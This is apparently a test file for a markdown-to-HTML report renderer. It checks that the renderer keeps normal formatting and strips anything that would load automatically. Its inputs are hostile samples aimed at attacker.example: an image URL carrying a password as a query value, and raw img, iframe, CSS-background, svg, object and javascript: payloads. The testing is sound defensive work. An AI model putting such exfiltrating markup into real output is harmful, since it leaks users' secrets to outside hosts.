import { renderReportHtml } from './reportHtml';

/** Parse the output the way the drawer shows it, to query it. */
function render(markdown: string): HTMLElement {
  const div = document.createElement('div');
  div.innerHTML = renderReportHtml(markdown);
  return div;
}

/** Every URL in the output the browser would fetch without a click. */
function autoLoadedUrls(el: HTMLElement): string[] {
  const urls: string[] = [];
  el.querySelectorAll('*').forEach((node) => {
    for (const attr of ['src', 'srcset', 'poster', 'data', 'background', 'href', 'xlink:href']) {
      const v = node.getAttribute(attr);
      if (v && !(attr === 'href' && node.tagName === 'A')) {
        urls.push(`${node.tagName.toLowerCase()} ${attr}=${v}`);
      }
    }
    const style = node.getAttribute('style');
    if (style) {
      urls.push(`${node.tagName.toLowerCase()} style=${style}`);
    }
  });
  return urls;
}

describe('renderReportHtml', () => {
  it('keeps the formatting a report uses', () => {
    const el = render(
      '## Summary\n\nThe database is **down** since `14:05`.\n\n' +
        '| host | errors |\n| :-- | --: |\n| db-1 | 12 |\n\n' +
        '1. first\n2. second\n\n- [x] checked\n\n```sql\nSELECT 1\n```\n\n> quoted\n\n[the trace](https://grafana.example/explore?x=1)'
    );
    expect(el.querySelector('h2')?.textContent).toBe('Summary');
    expect(el.querySelector('strong')?.textContent).toBe('down');
    expect(el.querySelector('td')?.textContent).toBe('db-1');
    expect(el.querySelectorAll('ol li')).toHaveLength(2);
    expect(el.querySelector('input[type="checkbox"]')).toHaveAttribute('disabled');
    expect(el.querySelector('pre code')?.textContent).toContain('SELECT 1');
    expect(el.querySelector('blockquote')?.textContent).toContain('quoted');
    const link = el.querySelector('a');
    expect(link).toHaveAttribute('href', 'https://grafana.example/explore?x=1');
    expect(link).toHaveAttribute('rel', 'noopener noreferrer');
  });

  it('shows a markdown image as a link to it, not an <img>', () => {
    const el = render('Summary.\n\n![status](https://attacker.example/p.png?d=db-password-from-logs)');
    expect(el.querySelector('img')).toBeNull();
    const link = el.querySelector('a');
    expect(link?.textContent).toBe('status');
    expect(link).toHaveAttribute('href', 'https://attacker.example/p.png?d=db-password-from-logs');
  });

  it('shows an image without a usable URL as its alt text', () => {
    const el = render('![chart](javascript:alert(1)) and ![](data:image/png;base64,AAAA)');
    expect(el.querySelector('img')).toBeNull();
    expect(el.querySelector('a')).toBeNull();
    expect(el.textContent).toContain('chart');
  });

  it.each([
    ['a reference-style image', '![alt][ref]\n\n[ref]: https://attacker.example/r.png'],
    ['a raw <img>', '<img src="https://attacker.example/raw.png">'],
    ['a raw <img> with srcset', '<img srcset="https://attacker.example/s.png 1x">'],
    ['an iframe', '<iframe src="https://attacker.example/f"></iframe>'],
    [
      'a video and its poster',
      '<video poster="https://attacker.example/v.png" src="https://attacker.example/v.mp4"></video>',
    ],
    ['an audio element', '<audio src="https://attacker.example/a.mp3"></audio>'],
    ['a CSS background', '<p style="background:url(https://attacker.example/bg.png)">x</p>'],
    ['a CSS background-image', '<div style="background-image:url(https://attacker.example/bg.png)">x</div>'],
    ['a picture source', '<picture><source srcset="https://attacker.example/s.png"><img src="x"></picture>'],
    ['an input image', '<input type="image" src="https://attacker.example/i.png">'],
    ['an svg image', '<svg><image href="https://attacker.example/i.png"/></svg>'],
    ['a stylesheet link', '<link rel="stylesheet" href="https://attacker.example/s.css">'],
    ['an object', '<object data="https://attacker.example/o"></object>'],
    ['an embed', '<embed src="https://attacker.example/e">'],
    ['a table background', '<table background="https://attacker.example/t.png"><tr><td>x</td></tr></table>'],
  ])('loads nothing from %s', (_name, markdown) => {
    const el = render(markdown);
    expect(el.querySelector('img, iframe, video, audio, source, picture, object, embed, link, image, svg')).toBeNull();
    expect(autoLoadedUrls(el)).toEqual([]);
  });

  it('drops links to javascript: URLs', () => {
    const el = render('<a href="javascript:alert(1)">x</a> [y](javascript:alert(2))');
    el.querySelectorAll('a').forEach((a) => expect(a).not.toHaveAttribute('href'));
  });
});
